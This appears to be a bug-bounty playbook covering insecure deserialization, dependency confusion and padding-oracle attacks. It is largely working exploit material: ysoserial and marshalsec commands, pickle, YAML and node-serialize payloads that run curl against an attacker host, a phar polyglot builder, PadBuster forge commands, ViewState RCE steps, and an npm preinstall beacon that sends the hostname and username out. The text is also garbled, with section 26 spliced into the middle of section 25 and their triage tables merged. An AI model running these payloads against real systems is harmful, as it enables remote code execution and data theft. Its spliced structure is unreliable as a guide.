## 24. INSECURE DESERIALIZATION  🧬
> When an app rebuilds objects from attacker-controlled bytes, the deserializer can be steered into calling existing "gadget" methods that end in code execution. Almost always **RCE / Critical**. The hunt is: (1) find a sink that deserializes untrusted input, (2) confirm the wire format from its magic bytes, (3) reach for the language's known gadget chain.
>
> **.NET `__VIEWSTATE` deserialization is NOT here** — it lives in the Padding Oracle & Crypto Misuse class (ViewState → ysoserial.net gadget → RCE). This class covers PHP, Java, Python, and Node.

### Root Cause
```php
// PHP — VULNERABLE: user bytes hit unserialize()
$obj = unserialize($_COOKIE['prefs']);          // attacker controls the cookie

// SECURE: use a flat format with no object instantiation
$obj = json_decode($_COOKIE['prefs'], true);     // JSON builds no objects → no gadgets
```
The bug is never "deserialization" alone — it is deserialization of **untrusted** data into a language that auto-invokes magic methods (`__wakeup`, `readObject`, `__reduce__`) on reconstruction. Those methods are the trigger; gadget chains already present in the app's libraries do the rest.

### Detection
Grep the source (or decompiled JARs / JS bundles) for the sink, then confirm on the wire.

```bash
# PHP — unserialize on request data
grep -rniE "unserialize *\(" --include="*.php" | grep -iE "GET|POST|REQUEST|COOKIE|input|file_get_contents"
# PHP phar trigger — ANY file op on a user-controlled path can deserialize (pre-8.0 implicit, 8.0+ via getMetadata)
grep -rniE "file_(get_contents|exists)|fopen|is_(file|dir)|getimagesize|md5_file|copy|unlink|require|include" --include="*.php"

# Java — the readObject sink + the gadget-bearing libs
grep -rniE "readObject|readUnshared|ObjectInputStream|XMLDecoder|readValue.*enableDefaultTyping|@class" --include="*.java"
grep -rniE "commons-collections|commons-beanutils|groovy-all|spring-core|c3p0|rome" pom.xml build.gradle 2>/dev/null

# Python — pickle / yaml / jsonpickle
grep -rniE "pickle\.loads|cPickle|yaml\.load\(|jsonpickle\.decode|marshal\.loads|shelve\.open" --include="*.py" | grep -v "yaml.safe_load"

# Node — node-serialize / funcster / serialize-to-js
grep -rniE "node-serialize|\.unserialize\(|funcster|serialize-to-js" --include="*.js" --include="*.ts"
```

**Wire signatures — fingerprint the blob before you attack it.** Decode any opaque cookie / hidden field / param and look at the first bytes:

| Decoded prefix | Bytes | Format → gadget toolkit |
|---|---|---|
| `O:` / `a:` / `s:` | `4f 3a` / `61 3a` | PHP serialized object/array → build POP chain by hand |
| `rO0AB` (base64) | `ac ed 00 05` raw | Java serialized stream → **ysoserial** |
| `aced0005` (hex) | same | Java, hex-encoded → ysoserial |
| `gASV` / `gAJ` / `\x80\x04` / `\x80\x03` | `80 04` / `80 03` | Python pickle (protocol 4/3) → `__reduce__` |
| `{"...":"_$$ND_FUNC$$_..."}` | — | Node `node-serialize` → IIFE RCE |
| `PK\x03\x04` + `.phar` | `50 4b 03 04` | PHP Phar archive → phar:// trigger |
| `<java ...` / `<object class=` | — | Java `XMLDecoder` → direct method calls |

> **Key insight:** base64 starting with `rO0AB` is the single highest-signal string in bug bounty deserialization. It is `ac ed 00 05` (Java stream magic) base64-encoded — find it in a cookie, header, hidden field, or message body and you very likely have ysoserial-grade RCE.

### Bypass Techniques

**PHP — `__wakeup` property-count bypass (CVE-2016-7124, PHP < 5.6.25 / < 7.0.10).** If `__wakeup()` re-validates or resets your object, declare **more** properties in the serialized string than actually exist — PHP aborts the `__wakeup` call and your `__destruct`/`__toString` gadget still fires.
```php
O:4:"User":2:{s:4:"file";s:8:"/etc/pwd";...}   // normal — __wakeup runs
O:4:"User":3:{s:4:"file";s:8:"/etc/pwd";...}   // count 3 > real 2 → __wakeup SKIPPED, gadget survives
```

**PHP — POP chain (Property-Oriented Programming).** Chain magic methods across classes the app already loads: a controlled `__destruct()` or `__toString()` calls a method on a property you control, which calls another, ending in `system()` / `file_get_contents()` / `call_user_func()`.
```php
// Gadget: a class whose __toString reads a file you name
class FileViewer { public $filename;
    function __toString(){ return file_get_contents($this->filename); } }
// Payload reaches __toString by placing this object where the app echoes/concats it
O:10:"FileViewer":1:{s:8:"filename";s:11:"/etc/passwd";}
// Framework chains exist out of the box — Laravel, Symfony, Monolog, Guzzle (see phpggc)
```

**PHP — `phar://` trigger when there is no direct `unserialize()`.** Any file operation on a path you control deserializes a Phar's metadata. Upload a polyglot (valid JPEG **and** valid Phar — `phar` magic in the stub) through an image upload, then point a file-op param at `phar://uploads/evil.jpg`.
```php
// Build the phar locally (php.ini phar.readonly=Off)
$p = new Phar('evil.phar'); $p->startBuffering();
$p->setStub('GIF89a<?php __HALT_COMPILER();');           // image polyglot stub
$o = new Monolog\Handler\SyslogUdpHandler(...);           // a real POP gadget object
$p->setMetadata($o);                                      // <-- this gets unserialized on access
$p->addFromString('x','x'); $p->stopBuffering();
// Trigger: file_exists("phar://./uploads/evil.jpg") / getimagesize(...) / is_dir(...)
```
> PHP 8.0 stopped auto-unserializing Phar metadata on stream-wrapper ops — only explicit `Phar::getMetadata()` does it now. Still live on the huge installed base of PHP 7.x and on code paths that call `getMetadata()`.

**Java — ysoserial gadget generation.** Pick the chain by which vulnerable library is on the classpath (confirm via `/META-INF/MANIFEST.MF`, jar names, or a stack trace — see Error Disclosure class). CommonsCollections5/6 are the workhorses (Apache Commons Collections 3.1–3.2.1, CVE-2015-7501, CVSS 9.8).
```bash
# Encoded command (avoid shell-quoting hell) — CC6 works under JDK 8u71+ where CC5 breaks
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,BASE64CMD}|{base64,-d}|bash' > p.bin
java -jar ysoserial.jar CommonsCollections5 'curl http://attacker/$(whoami)' > p.bin   # blind/OOB confirm
base64 -w0 p.bin    # paste into a cookie / header / hidden field that decodes to a Java stream
```
**Java — JNDI gadget (when no CC on classpath but Jackson/JNDI lookup reachable).** Stand up a malicious LDAP/RMI server (`marshalsec`) and point the gadget at it; the server fetches and runs your remote class.
```bash
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://attacker:8000/#Exploit" 1389
# gadget JNDI URL → ldap://attacker:1389/Exploit   (Log4Shell-style fetch-and-run)
```
**Java — no native object stream?** Look for `XMLDecoder` (deserializes `<java><object class="...">` XML straight to method calls) and Jackson/`enableDefaultTyping` + `@class` polymorphic JSON, both of which give the same RCE without `ac ed 00 05` on the wire.

**Python — pickle `__reduce__` RCE.** `__reduce__` returns `(callable, args)` that the unpickler executes. One object = one command.
```python
import pickle, os
class Evil:
    def __reduce__(self):
        return (os.system, ('curl http://attacker/$(id|base64)',))   # OOB-confirm blind RCE
payload = pickle.dumps(Evil())     # send raw, or base64 it into the cookie/param
```
**Python — signed-cookie HMAC forgery (Flask / Django).** Flask sessions are signed, not encrypted — if you recover/guess `SECRET_KEY` (debug page, `/actuator`-style leak, GitHub, weak default), you re-sign a malicious payload. A Flask **filesystem** session whose cookie base64 starts with `gASV` is already pickle — forge a session file with a `__reduce__` object and RCE. Django's `PickleSerializer` signed-cookie sessions are the same primitive.
```bash
# Flask itsdangerous resign with a recovered key
flask-unsign --sign --cookie "{...}" --secret 'LEAKED_KEY'
# Brute the key against a captured cookie if it's weak/default
flask-unsign --unsign --cookie "<captured>" --wordlist /path/secrets.txt --no-literal-eval
```
**Python — `yaml.load` without a safe loader.** `yaml.load(data)` (no `Loader=SafeLoader`) instantiates arbitrary Python via `!!python/object/apply`.
```yaml
!!python/object/apply:os.system ["curl http://attacker/$(id)"]
```

**Node — `node-serialize` IIFE (CVE-2017-5941).** `unserialize()` will `eval` any property value prefixed `_$$ND_FUNC$$_`; append `()` to make it self-invoke on deserialize.
```js
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://attacker/$(id|base64)')}()"}
// base64 the JSON if the input is decoded first; the trailing () = immediate invocation
```

### Testing Checklist
```
[ ] Decode every opaque cookie / hidden field / token / message body → check first bytes vs the wire-signature table
[ ] rO0AB / ac ed 00 05 anywhere → Java stream → fingerprint libs (MANIFEST.MF, jar names, stack trace) → ysoserial
[ ] O:/a:/s: in a param → PHP — try __wakeup count bump, then a phpggc framework POP chain
[ ] gASV / \x80\x04 → Python pickle → __reduce__ object; if Flask/Django session, hunt SECRET_KEY first
[ ] node-serialize in a JS bundle → send _$$ND_FUNC$$_ IIFE
[ ] No direct sink? PHP file-op param → upload image-polyglot phar → phar:// trigger
[ ] Confirm BLIND RCE out-of-band (curl/nslookup to your Collaborator/interactsh) — never trust a 500 alone
[ ] Use phpggc (PHP) / ysoserial (Java) — do NOT hand-roll a chain you can generate
```

### Real Paid Examples
- **CVE-2015-7501 (Apache Commons Collections, CVSS 9.8)** — `ac ed 00 05` Java stream + CommonsCollections gadget = unauthenticated RCE; the canonical pattern behind hundreds of enterprise-app deserialization bounties.
- **CVE-2017-5941 (node-serialize)** — `unserialize()` of a `_$$ND_FUNC$$_` IIFE = RCE; pattern recurs wherever an app feeds request JSON straight into `node-serialize.unserialize`.
- Arbitrary file delete via phar:// deserialization — disclosed on HackerOne (report 921288); phar metadata POP chain reaching a file-op gadget.
- PHP framework POP chains (Laravel, Symfony, Monolog, Guzzle) — gadget chains shipped in phpggc are repeatedly used in bug-bounty unserialize findings; RCE Critical when a sink reaches request data.
- Pattern seen on HackerOne/Bugcrowd: Flask filesystem session cookies prefixed `gASV` (pickle) + leaked `SECRET_KEY` from a debug surface → forged session → RCE.

### Chain Escalation
```
rO0AB Java stream + vulnerable lib (CC/Spring/Groovy) -> ysoserial gadget          RCE / Critical
PHP unserialize(request) + phpggc framework POP chain -> system()                  RCE / Critical
phar:// via image-polyglot upload + file-op sink -> metadata POP chain             RCE / Critical (or file delete/read)
Python pickle.loads(request) -> __reduce__ -> os.system                            RCE / Critical
Flask/Django signed session + leaked SECRET_KEY -> forged pickle session           RCE / Critical (chain from secret leak)
node-serialize unserialize(request) -> _$$ND_FUNC$$_ IIFE                          RCE / Critical
XMLDecoder / Jackson @class polymorphic JSON (no ac ed magic) -> method-call RCE   RCE / Critical
__wakeup-bypassed PHP object reaching __toString file read (no command exec)       High (LFI / SSRF, info disclosure)
Deserialization sink confirmed but NO gadget on classpath / blind w/ no OOB proof  N/A — not submittable until you land code exec or OOB callback
```
> Deserialization is one of the few classes where a single request is plausibly Critical — but **only with a working PoC**. A `rO0AB` blob or an `unserialize()` grep hit with no demonstrated gadget execution is N/A. Land OOB (Collaborator/interactsh callback) or command output, or kill it. Where the encrypted blob also leaks a padding oracle, see the Padding Oracle & Crypto Misuse class for the ViewState/forge-the-blob path.
## 25. DEPENDENCY CONFUSION / SUPPLY CHAIN  📦

> When an org's build pulls from **both** a private registry and the public one, an attacker who publishes a public package with the **same name + a higher version** can get their code executed inside the org's CI/dev machines. Alex Birsan's 2021 research made **$130k+ across 35 companies** (Apple, Microsoft, PayPal, Netflix, Uber, Tesla) this way — and it is still live: Microsoft Security documented 33 malicious npm packages abusing it in May 2026.
>
> **The entire bug is "can your code RIGHT NOW execute on their infra?"** — a DNS/HTTP callback from their network is the proof. No callback = no bug. This class has the hardest ethical line in the skill: **PoC fires a callback ONLY, never a real payload.**

### Root Cause
The package-manager resolver prefers **highest version across all configured registries** instead of pinning name→registry origin.

```bash

## 26. PADDING ORACLE & CRYPTO MISUSE
> Apps encrypt session data, settings, or state into cookies / hidden fields / URL params to make them tamper-proof. When the **decryption** path leaks whether padding is valid (via differential responses), an attacker without the key can decrypt **and forge** arbitrary plaintexts. ASP.NET ViewState, Rails session cookies, and home-grown CBC-encrypted cookies remain common targets. Also covers ECB block-repetition and weak-hash quick-wins.

### Identifying Padding Oracle Candidates
| Signal | What it means |
|---|---|
| Cookie / token is base64 or hex, decoded length is multiple of 8 or 16 | CBC mode candidate |
| `__VIEWSTATE` hidden field in form | ASP.NET — classic padding-oracle / ViewState-forgery target |
| Rails <= 4.0 `_app_session` cookie not signed-then-encrypted | Padding oracle candidate (CVE-2013-0156 lineage) |
| Java JEE `JSESSIONID` longer than usual (>64 chars base64) | Some app servers encrypt session — test for oracle |
| Custom `auth=...`, `state=...`, `data=...` opaque blobs | Always worth probing |

### Response-Signal Triangulation (1-byte flip test)
Flip the last byte of the ciphertext and watch response:

```
500 Internal Server Error  =  STRONG signal — app leaks padding error directly
401/403 + different body length than normal "wrong creds"  =  Possible — diff-based oracle
200 + same body  =  Not exploitable (or oracle is timing-based, much slower attack)
```

### Mechanics (one-paragraph version)
CBC decryption: `plaintext_block_n = decrypt(ciphertext_block_n) XOR ciphertext_block_{n-1}`. By **mutating block_{n-1}** one byte at a time and observing whether padding validates on `block_n`, an attacker recovers `decrypt(block_n)` byte-by-byte (256 tries per byte; 16 bytes per block = ~4096 requests). Same primitive lets you **forge** any plaintext: given known mapping for one block, compute the ciphertext that decrypts to your target.

### PadBuster — Decrypt and Forge

```bash
# Install
gem install padbuster
# or: git clone https://github.com/AonCyberLabs/PadBuster && cd PadBuster

# DECRYPT mode — recover plaintext of a cookie
padbuster https://target.com/page CIPHERTEXT 16 \
  --cookies "auth=CIPHERTEXT" \
  --encoding 0    # 0=base64, 1=lower hex, 2=upper hex, 3=base64+url-safe

# ENCRYPT mode — forge ciphertext for a chosen plaintext
padbuster https://target.com/page CIPHERTEXT 16 \
  --cookies "auth=CIPHERTEXT" \
  --plaintext "user=admin&role=root"
```

Switches that matter when the oracle is noisy:
- `-error "Internal Server Error"` — explicit signature string for "bad padding"
- `--prefix "known_block"` — if you know a leading plaintext block, anchor against it
- `--no-iv` — when IV is part of the cookie (some implementations strip it)

### ASP.NET ViewState — Padding Oracle to RCE Chain (CVE-2010-3332 lineage)
The crown-jewel target. If `__VIEWSTATE` validation/decryption is CBC and leaks padding errors, the chain is:

```
1. Capture __VIEWSTATE from any page (form hidden field, view-source)
2. Run PadBuster against the page that processes the postback -> recover machineKey-equivalent oracle
3. Use ysoserial.net to build a ViewState payload that triggers .NET deserialization gadget:
     ysoserial.exe -p ViewState -g TextFormattingRunProperties \
       -c "powershell ..." --decrypt KEY --validationkey KEY \
       --validationalg HMACSHA256 --decryptionalg AES
4. Submit forged __VIEWSTATE in POST -> RCE under app pool identity
```

Cheaper variant when machineKey is leaked elsewhere (web.config exposure via path traversal, `/elmah.axd`, `/trace.axd`, `.git/` exposure): skip PadBuster, jump straight to ysoserial.net.

### Bonus — Weak Crypto Quick Wins (no padding oracle needed)

```
ECB mode detection
  Encrypt repeated plaintext: AAAAAAAAAAAAAAAAAAAAAAAAAAAA (32 A's, two 16-byte blocks)
  If ciphertext blocks are IDENTICAL bytes -> ECB confirmed -> block-swap / replay attacks viable

Weak password hash
  hashid <hash>  ->  identifies algorithm (MD5/SHA1/bcrypt/etc.)
  MD5/SHA1 unsalted + leaked user table -> crackstation.net / hashcat -m 0 / -m 100

"Base64 as encryption"
  Cookie that decodes via base64 to readable JSON / key=value pairs = no actual encryption
  Modify the plaintext, re-encode, submit -> privilege change with zero cryptanalysis

Static IV / Reused nonce (CBC or GCM)
  Two ciphertexts of equal length with byte-identical leading blocks -> likely static IV
  Allows known-plaintext attacks and bit-flipping on the first block
```

### Chains That Pay
```
Padding oracle on session cookie -> decrypt -> forge admin cookie               Critical (ATO)
ViewState padding oracle -> ysoserial.net deserialization gadget -> RCE         Critical
Padding oracle on opaque state param -> tampered state survives integrity check Medium/High
ECB block-swap on encrypted cookie -> role escalation                           High
Weak hash + small user table leak -> password recovery                          High
"Base64 as encryption" cookie -> tamper plaintext -> privilege change           High
Padding oracle confirmed, no forge path applicable (read-only data)             Medium (info disclosure)
Padding oracle suspected but only timing differential (no status/length diff)   Low/Info (chain only)

# VULNERABLE — internal pkg "acme-auth-utils" lives only on the private registry,
# but the resolver also checks public npm. Attacker publishes acme-auth-utils@99.0.0
# to public npm → resolver sees 99.0.0 > internal 1.4.2 → installs the attacker's.
npm install            # no scope, no lockfile pin, registry fallback enabled

# SECURE — scoped name bound to a registry; attacker can't publish under the scope
# @acme/auth-utils  +  .npmrc: @acme:registry=https://npm.internal.acme.com
# pip: --require-hashes   Maven: <checksumPolicy>fail</checksumPolicy>   Go: committed go.sum + -mod=readonly
```

### Detection — Step 1: harvest internal package names
The whole attack starts with a name the org uses internally but hasn't reserved publicly. Where they leak:

```bash
# (1) Leaked package.json / lockfiles in public GitHub repos & gists
# GitHub code search (web or gh): find dependency blocks referencing the org
#   "dependencies" "acme-" filename:package.json
#   filename:package-lock.json acme       filename:yarn.lock @acme
#   filename:requirements.txt acme        filename:Gemfile acme   filename:pom.xml acme

# (2) JS bundles on the org's own sites — the most reliable source (recon already has these)
#     require('internal-pkg') / import survives bundling; webpack chunk comments leak names
grep -rhoE "require\(['\"][@a-z0-9._/-]+['\"]\)" recon/$TARGET/js/ | sort -u
grep -rhoE "from ['\"]@[a-z0-9-]+/[a-z0-9._-]+['\"]" recon/$TARGET/js/ | sort -u   # scoped imports
# Webpack/Vite source maps map minified back to original module paths:
grep -rhoE '"[@a-z0-9._/-]+"' recon/$TARGET/js/*.map 2>/dev/null | grep -iE "$ORGKEYWORD" | sort -u

# (3) .npmrc / .pip.conf / .gemrc / settings.xml referencing an internal registry host
#     (these confirm a private registry EXISTS — i.e. the fallback condition is plausible)
grep -rniE "registry=|index-url|@[a-z]+:registry|nexus|artifactory|verdaccio|packagecloud" recon/$TARGET/

# (4) Error messages / 404s — an internal registry 404 or a stack trace naming a module
#     "Cannot find module 'acme-internal-sdk'"  /  "No matching distribution found for acme-..."
```

```
Other leak spots worth a look:
  Dockerfile / docker-compose       COPY .npmrc, RUN npm i acme-internal
  CI configs                        .github/workflows/*.yml, .gitlab-ci.yml, Jenkinsfile (npm/pip install lines)
  Public Postman/Swagger/SDK docs   sample "npm install @acme/..." snippets
  source-map module paths           webpack:///./node_modules/acme-... in *.js.map
```

### Detection — Step 2: confirm the name is UNCLAIMED on the public registry
This is the **kill switch**. If the public registry already serves that name, it's N/A — either the org owns it (safe) or someone else does (out of your hands).

```bash
# npm  — 404 / "is not in this registry" = claimable; any result = STOP, already taken
npm view acme-auth-utils            # E404 → unclaimed
# pip  — no matching distribution = claimable
pip index versions acme-internal-sdk 2>&1 | grep -i "no matching\|not found"
# RubyGems
gem list -r acme_internal           # empty = claimable
# Maven Central — check the groupId/artifactId path resolves
curl -s -o /dev/null -w "%{http_code}\n" \
  "https://repo1.maven.org/maven2/com/acme/internal-lib/"   # 404 = not on Central
```

> **Only proceed if BOTH are true: (a) name is used internally, (b) name is unclaimed on the public registry the org's build can reach.** Speculative "they might pull from public" with no evidence the build does so is N/A on most programs.

### The Responsible-Disclosure PoC — CALLBACK ONLY, NEVER A PAYLOAD
Publish a **benign placeholder** whose only job is to fire a DNS/HTTP beacon proving execution on the org's infra. This is the single most important boundary in this skill.

```json
// package.json — npm. The scripts hook runs on `npm install`.
{
  "name": "acme-auth-utils",
  "version": "99.0.0",                 // higher than internal so the resolver prefers it
  "description": "bug bounty PoC placeholder — contact security@yourhandle, see README",
  "scripts": {
    "preinstall": "node beacon.js"     // preinstall fires even if install later aborts
  }
}
```

```js
// beacon.js — the ONLY thing it does: one DNS/HTTP callback proving "code ran here".
// PERMITTED: hostname + whoami + cwd, ONLY to prove a real corporate host (not a registry
// scanner) ran it, and ONLY if the program's policy doesn't forbid host metadata.
// FORBIDDEN: reverse shell, reading files, dumping env/secrets, persistence, lateral movement,
//            anything beyond proving execution. A real payload turns a bounty into a CFAA problem.
const os = require('os');
const id = `${os.hostname()}.${require('os').userInfo().username}`.replace(/[^a-z0-9.-]/gi,'-');
// DNS callback — survives egress-filtered corp networks (Birsan's choice). Use a logging DNS host:
require('dns').lookup(`${id}.YOURID.oast.fun`, () => {});      // interactsh / Burp Collaborator / dnsbin
// Optional HTTP callback as a second signal (only if egress allows):
try { require('https').get(`https://YOURID.oast.fun/?h=${id}`, () => {}); } catch (e) {}
```

```bash
# Publish, then WAIT for a callback from THEIR network. Do not report before it fires.
npm publish                          # PyPI: python -m build && twine upload ; gem build && gem push
# When a hit lands, confirm it's the TARGET, not an automated registry scanner:
#   - ARIN/whois the source IP → does it belong to the org / their cloud account?
#   - hostname pattern matches their naming? cwd looks like a CI runner / dev box?
# Then UNPUBLISH / deprecate immediately and report. Leaving a higher version live is a DoS.
npm unpublish acme-auth-utils@99.0.0
```

> **Submission rule:** a confirmed callback **from the target's infrastructure** = real RCE-class impact, payable. A callback only from npm's/PyPI's own crawler infra = N/A false positive. No callback at all = N/A. Many hunters report prematurely and get closed Informative; wait for the genuine hit.

### Variants by ecosystem

| Ecosystem | Execution hook | Where names leak | Confirm unclaimed |
|---|---|---|---|
| **npm / yarn / pnpm** | `preinstall`/`postinstall` script | `package.json`, lockfiles, JS bundle `require()`, `.npmrc` | `npm view <name>` → E404 |
| **pip / PyPI** | `setup.py` runs on install (`cmdclass`/`install`) | `requirements.txt`, `setup.py`, `pyproject.toml`, `.pip/pip.conf` `index-url` | `pip index versions <name>` |
| **Maven / Gradle** | no install hook — confusion = build pulls poisoned artifact | `pom.xml` groupId/artifactId, `settings.xml` (Nexus/Artifactory repo) | Maven Central path 404 |
| **RubyGems** | `extconf.rb` / gemspec native-ext build step | `Gemfile`, `*.gemspec`, `.gemrc` source list | `gem list -r <name>` empty |
| **NuGet / Go** | NuGet: install scripts; Go: build-time only | `*.csproj`, `nuget.config`; `go.mod` (less exploitable — proxy + go.sum) | registry lookup 404 |

> **Scoped-name nuance (npm):** `@acme/auth-utils` is NOT confusable unless the scope `@acme` is **unregistered** on public npm — then an attacker can register the scope and publish under it. Unscoped names (`acme-auth-utils`) are the classic, easier case. Check whether the scope itself is claimable.

### Scope Caveats — what's submittable vs N/A
```
Confirmed callback FROM target infra (ARIN-verified)          = High/Critical (RCE-class) — submit
Internal name unclaimed + private registry confirmed,         = Low/Info, often N/A — "speculative, no
  but NO callback / can't prove their build pulls public         proof of execution" closes it
Internal name already on public npm/PyPI (org or 3rd-party)   = N/A (not exploitable by you)
Org pins all deps to scope/lockfile-with-integrity/hashes     = N/A (resolver can't be confused)
Internal package NEVER published publicly + program says      = N/A (Facebook-style rejection: not in scope)
  that's required
Typosquat (similar name, not exact internal name)             = usually N/A on BBPs — low signal, treat as separate
```

> **Per-program reality:** Netflix marks shared-root-cause dep-confusion reports as Duplicate but accepts clear evidence of execution from infra. Facebook rejected a report where the internal package was never on npmjs.com. Always read the program's supply-chain policy before publishing anything — and never publish a package the program hasn't put package registries in scope for.

### Real Paid Examples
- **$130,000+** — Alex Birsan's 2021 research across 35 companies (Apple, Microsoft, PayPal, Netflix, Uber, Tesla, Yelp, Shopify); DNS-callback PoCs only, 200+ benign packages on npm/PyPI/RubyGems
- **$5,000** — RCE via dependency confusion, callback proving execution (username/hostname/cwd), HackerOne writeup
- **$2,500** — RCE via an unclaimed Node package pulled into a target's build (HackerOne writeup)
- pattern seen on HackerOne — Sifchain disclosed dependency-confusion report (public disclosure #1187816)
- Still active in 2026: Microsoft Security documented 33 malicious npm packages abusing dependency confusion to profile developer environments (May 2026) — proves the resolver flaw persists at scale

### Chains That Pay
```
Leaked package.json on GitHub -> unclaimed name -> callback PoC fires from CI       Critical (RCE on build infra)
JS bundle require('internal') -> unclaimed -> callback from dev laptop              High/Critical
.npmrc internal-registry ref -> confirms fallback config -> confusion confirmed     supports the chain
Callback proves exec -> (DO NOT escalate to real RCE) -> report exec proof only     Critical, stays ethical
Internal name found but already public / fully pinned                               N/A — kill it, move on
```

### Triage
```
1-byte flip on cookie -> 500, PadBuster confirms decryption/forge end-to-end    Critical
ViewState padding oracle + ysoserial RCE PoC                                    Critical
ECB block repetition detected + structured data + working swap attack           High
Weak hash + actual password recovery in PoC                                     High
"Base64 as encryption" + working privilege change PoC                           High
Crypto oracle suspected but no working tamper/decrypt PoC                       N/A (chain only)
Callback fired from target-owned IP (ARIN-verified) + name was unclaimed   = Critical/High — RCE-class, submit
Callback fired but only from registry-scanner IP                           = N/A (false positive)
Name unclaimed + private registry config proven, no callback yet           = wait; premature report = Informative
Name already claimed on public registry                                    = N/A (not exploitable)
Deps fully scoped + lockfile integrity + hash-pinned                       = N/A (not confusable)
Real payload used instead of a benign callback                             = STOP — do not submit, legal/ethical breach

```